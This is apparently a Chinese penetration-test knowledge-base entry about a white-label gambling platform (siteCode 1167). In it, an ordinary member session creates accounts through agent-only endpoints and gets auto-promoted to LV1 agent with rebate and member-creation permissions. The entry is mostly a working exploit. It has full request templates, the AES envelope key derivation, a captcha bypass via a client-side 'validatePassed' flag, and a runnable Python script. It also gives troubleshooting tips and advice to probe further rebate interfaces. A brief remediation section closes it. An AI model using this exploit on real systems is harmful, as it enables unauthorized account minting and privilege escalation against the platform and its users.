# WG-lobby 白标盘 siteCode=1167：普通会员越权调用代理写口铸号 → 服务端自动晋升 LV1 代理并下发权限位

## 0. 与同族条目的区别（先看，别抄错结论）

| | kb 786/790/797/800/805 | **kb 1261（siteCode=1863）** | **本条（siteCode=1167）** |
|---|---|---|---|
| 调用身份 | 匿名（token=公开 staticToken，k1，无 uid） | account_type=2 会员会话 | account_type=2 会员会话 |
| 建号 | 落库 | 落库 + 强绑 parent | 落库 + 强绑 parent |
| promoteLevelId | — | 0 → 1(LV1) | 0 → 1(LV1) |
| **代理权限位** | — | 结论写「未取得代理后台角色、别写成提权到代理」 | **agentPermission 回 rebatePermission=true、createMemberPermission=true（本条新增，与 1261 的边界相反）** |
| 会话取得 | — | register%0a 零验证码 | **login%0a + validatePassed:1（见 kb 1309）** |

> 结论差异是租户级的：1863 上只发生"身份位移"，1167 上服务端真的把权限位下发为 true。别把 1261 的阴性边界套到 1167，也别把本条当成"拿到代理后台管理权"（仍无资金/审核面）。

## 1. 前置条件

1. `/hall/api` 前缀可达（本例 CDN 落地域 `d28sv6t2zi4o72.cloudfront.net`；源站/落地域均可）。
2. 头固定：`siteCode: 1167`、`currency: USDT`（租户启用币种，写错回 410099 / currency closed，不是修好了）、
   `x-version: 9`、`x-data-mode: chipher`、`Content-Type: text/plain`。
3. 一个 `account_type=2` 的普通会员会话（session_key + uid）。1167 户取法：
   `POST /hall/api/member/login%0a` 或 `/member/register` 带客户端字段 `validatePassed:1`
   （该户 `login_validate_mode=11`，详见 kb 1309）。
4. 信封（选错必回 41060「操作失败」）：
   ```text
   staticToken = GET /hall/api/gohal/getSysInfo?os_type=4 -> data.token   # 公开值，非用户凭据
   k1          = md5(staticToken + md5hex(staticToken))[2:18]           # 无会话路由
   kuid        = md5(session_key + str(uid))[:16]                       # 有会话路由(agent/promote/**)
   body        = base64( AES-128-CBC(key, iv="5421698523412578", zeroPad(json)) )
   ```
   有会话路由需额外头：`token: <session_key>`、`x-object-id: {"uid":"<uid>"}`。
5. python3 + pycryptodome；本机有系统代理时 `trust_env=False` / `--noproxy '*'`。

## 2. 复现步骤

### 2.1 匿名取公开 staticToken

```http
GET /hall/api/gohal/getSysInfo?os_type=4 HTTP/1.1
Host: <CDN_HOST>
siteCode: 1167
currency: USDT
```

```json
200 {"code":1,"data":{"token":"<STATIC_TOKEN>","login_validate_mode":11, ...}}
```

### 2.2 取得普通会员会话（validatePassed 绕过 geetest）

```http
POST /hall/api/member/login%0a HTTP/1.1
Host: <CDN_HOST>
siteCode: 1167
currency: USDT
x-version: 9
x-data-mode: chipher
token: <STATIC_TOKEN>
Content-Type: text/plain

<base64(AES-128-CBC(k1, IV, zeroPad({
  "username":"<MEMBER>","userpass":"<REDACTED>","loginType":1,
  "os_type":4,"clientType":5,"validatePassed":1
})))>
```

```json
200 {"code":1,"data":{"session_key":"<REDACTED>","jwt_token":"<REDACTED>","currency":"USDT","vip_level":0}}
```

确认是普通会员（不是代理），否则本条的提权结论无意义：

```http
POST /hall/api/member/v2/user/info      （kuid 信封，token=session_key）
-> {"code":1,"data":{"basic":{"username":"<MEMBER>","accountType":2,"userStatus":1}}}
```

记下 `uid`（本例 361584028）与 `session_key`，派生 `kuid`。

### 2.3 用会员会话调代理专属写口铸号（核心）

单号版：

```http
POST /hall/api/agent/promote/createAccountV2 HTTP/1.1
Host: <CDN_HOST>
siteCode: 1167
currency: USDT
x-version: 9
x-data-mode: chipher
Content-Type: text/plain
token: <SESSION_KEY>
x-object-id: {"uid":"<UID>"}

<base64(AES-128-CBC(kuid, IV, zeroPad({
  "username":"<SUB1>","password":"<REDACTED>","nickname":"x","remark":"x",
  "phone":"","rateList":[],"accountType":15
})))>
```

```json
200 {"code":1,"msg":"返回成功"}
```

批量版（用于累积直属下级数）：

```http
POST /hall/api/agent/promote/batchCreateAccount HTTP/1.1
（同上头，kuid 信封）

{"accountType":2,"list":[{"username":"<SUB2>","password":"<REDACTED>"}]}
```

```json
200 {"code":1,"msg":"返回成功","data":{"succeedList":[{"username":"<SUB2>","password":"<REDACTED>"}],"failedList":null}}
```

### 2.4 验真：新号能登录，且父关系由服务端强制绑定

```http
POST /hall/api/member/login%0a        （k1 信封，token=STATIC_TOKEN）
{"username":"<SUB1>","userpass":"<REDACTED>","loginType":1,"os_type":4,"clientType":5,"validatePassed":1}
-> 200 {"code":1,"data":{"session_key":"<SUB_SESSION>"}}
```

```http
POST /hall/api/member/v2/user/info    （新号 kuid 信封）
-> accountType=2

POST /hall/api/agent/promote/agentBasic   （新号 kuid 信封）
-> {"code":1,"data":{"parentUserIdx":361584028,"parentUsername":"<MEMBER>","promoteLevelId":0}}
```

`parentUserIdx` 指向攻击者会员账号 —— 建号请求里从未传过，绑定由服务端完成。

### 2.5 直属下级达阈值 → 服务端自动晋升 LV1 并下发权限位

```http
POST /hall/api/agent/promote/indexInfoV2   （攻击者 kuid 信封，体 {}）
-> directMembers: 0 -> 3 -> 6

POST /hall/api/agent/promote/agentBasic
-> {"code":1,"data":{"promoteLevelId":1,"promoteLevelName":"LV1","isProAgent":false}}

POST /hall/api/agent/credit/agentCenter/agentPermission
-> {"code":1,"data":{"rebatePermission":true,"createMemberPermission":true,
                      "equityPermission":false,"loanPermission":false}}

POST /hall/api/agent/promote/myTotalData
-> {"totalMember":6,"directMember":6, ...}
```

`promoteLevelId` 由 0 变 1、且两个权限位翻为 true —— 这是无需任何代理审批/审核的自动提权，
不是"只是多了几个下级"。

### 2.6 最小可复用脚本

```python
#!/usr/bin/env python3
# usage: python3 p.py <base_url> <siteCode> <currency> <member_user> <member_pass>
# 前置：member/login%0a 已可用 validatePassed:1 取得会话（本脚本先登录再越权建号）
import base64, hashlib, json, sys, urllib.request
from Crypto.Cipher import AES

BASE, SITE, CUR = sys.argv[1].rstrip("/"), sys.argv[2], sys.argv[3]
USER, PWD = sys.argv[4], sys.argv[5]
IV = b"5421698523412578"

md5h = lambda s: hashlib.md5(s.encode()).hexdigest()
def zpad(b):
    n = 16 - len(b) % 16
    return b + b"\x00" * n
def enc(key, obj):
    return base64.b64encode(
        AES.new(key, AES.MODE_CBC, IV).encrypt(
            zpad(json.dumps(obj, separators=(",", ":")).encode()))).decode()

def post(path, body, tok, extra=None):
    h = {"siteCode": SITE, "currency": CUR, "x-version": "9",
         "x-data-mode": "chipher", "Content-Type": "text/plain",
         "token": tok, "User-Agent": "Mozilla/5.0"}
    h.update(extra or {})
    r = urllib.request.Request(BASE + path, data=body.encode(), headers=h, method="POST")
    return urllib.request.urlopen(r, timeout=30).read().decode()

si = json.loads(urllib.request.urlopen(urllib.request.Request(
    BASE + "/hall/api/gohal/getSysInfo?os_type=4",
    headers={"siteCode": SITE, "currency": CUR, "User-Agent": "Mozilla/5.0"})).read())
st = si["data"]["token"]
k1 = md5h(st + md5h(st))[2:18].encode()
print("[*] staticToken", st, "mode", si["data"].get("login_validate_mode"))

d = json.loads(post("/hall/api/member/login%0a",
    enc(k1, {"username": USER, "userpass": PWD, "loginType": 1,
             "os_type": 4, "clientType": 5, "validatePassed": 1}), st))
sk, uid = d["data"]["session_key"], str(d["data"]["userId"])
kuid = md5h(sk + uid)[:16].encode()
hd = {"x-object-id": json.dumps({"uid": uid})}
print("[*] member session", sk[:8] + "***", "uid", uid)

print("[+] createAccountV2 ->", post("/hall/api/agent/promote/createAccountV2",
    enc(kuid, {"username": "sub" + uid[-6:], "password": PWD, "nickname": "x",
               "remark": "x", "phone": "", "rateList": [], "accountType": 15}), sk, hd))
print("[+] agentBasic     ->", post("/hall/api/agent/promote/agentBasic",
    enc(kuid, {}), sk, hd))
print("[+] agentPermission->", post("/hall/api/agent/credit/agentCenter/agentPermission",
    enc(kuid, {}), sk, hd))
```

## 3. 判据

| 现象 | 结论 |
|---|---|
| createAccountV2 回 200 `code=1`（data 空也无妨） | 越权写成立，账号已落库 |
| batchCreateAccount 回 `code=1` + `succeedList` | 批量铸号成立 |
| 新号能登录，`agentBasic.parentUserIdx=<攻击者uid>`、`parentUsername=<攻击者用户名>` | 服务端强制绑定父子关系 |
| `indexInfoV2.directMembers` / `myTotalData.directMember` 增长 | 写面真实影响数据面 |
| `agentBasic.promoteLevelId` 0→1 且 `promoteLevelName=LV1` | 自动晋升成立 |
| `agent/credit/agentCenter/agentPermission` 回 `rebatePermission=true`、`createMemberPermission=true` | **权限位真实下发 = 权限提升成立（这条是 1167 相对 1863 的关键增量）** |
| 任意请求回 `{"errorCode":41060,"code":0,"msg":"操作失败(error : <随机hex>)"}` | 信封键/填充错（会话路由误用 k1），**不是**权限拒绝，别误判成已修复 |
| 回 `410099 / currency closed` | siteCode 与 currency 不匹配 |

## 4. 失败时的常见原因

1. **信封键选错**：`agent/promote/**`、`agent/credit/**` 是会话路由，必须 `kuid=md5(session_key+uid)[:16]`；
   用 k1 → 41060。
2. **漏 `x-object-id`**：读面为空或行为不一致。
3. **拿到的不是普通会员**：user/info 里 `accountType != 2` 说明会话已是代理/临时号，测不出"越权提升"。
4. **租户/币种不对**：`siteCode` 必须与后端一致，`currency` 必须是该户启用币种。
5. **走了系统代理**：假 200 / 空体，`--noproxy '*'`。
6. **只看 createAccountV2 的空 data** 就判失败：必须以新号登录 + `indexDirect/indexInfoV2` 为准。
7. **把"提权"理解成拿到后台**：`isProAgent=false`，资金/审核面仍不可达（见下节）。

## 5. 影响边界（1167 实测阴性，别夸大）

- **成立**：普通会员（account_type=2）可调用代理专属写口真实铸号；新号可登录；父子关系由服务端强制绑定；
  直属下级累计到阈值后 `promoteLevelId` 0→1(LV1)，`agentPermission` 下发
  `rebatePermission=true`、`createMemberPermission=true`，`myTotalData` 显示 directMember 计数 ——
  属于服务端角色/权限校验缺失导致的真实权限提升，可继续用于返佣/下级管理类接口的进一步试探。
- **不成立**：
  - `agent/promote/transferFund` 回「专业代理才能向他人转账」；
  - `agent/promote/getPureAgentApplyInfo` 回「专业代理未开启申请」；
  - `backstage/system/status` 回 402；
  - 新人奖励领取（id=12030005，reward 极大值）回 `999001 活动不存在或者已过期`，余额前后均为 0；
  - 跨租户复用会话（siteCode 1090/978/1169）回 `410099 logged out`；
  - 密码重置路径回 1253/4020，未见绕过。
  即：拿到的是**代理层建号与返佣权限位**，不是资金控制权、不是管理后台。
- **复现纪律**：只建 2–3 个号证明写面与晋升即可，不要批量往生产库塞数据。

## 6. 关联

- kb 1261：同端点、siteCode=1863 的会员会话越权建号（同根因；该户边界为"无代理权限位"，与本条对照）。
- kb 1309：siteCode=1167 的 `validatePassed` 绕过 geetest，本条 2.2 用的会话获取原语。
- kb 786/790/797/800/805：同族**匿名**建号 / 会话链（k1 信封），与"会员会话"路线互补。
- kb 725 / kb 573：同 `agent/promote` 与 `agent` 配置面的未授权读（横向扩面）。
- kb 700：拿到会员/代理会话后的资金侧落点（转账确认单）。

## 7. 修复建议

`agent/promote/*` 所有写口做服务端角色校验（读 promoteLevelId 与权限位，拒绝普通会员）；
代理等级晋升必须由可信业务事件驱动并留审计，禁止仅凭客户端可批量伪造的直属下级数自动提权；
建号/注册加设备与 IP 频控；人机验证结果必须服务端二次校验，不采信客户端 `validatePassed`。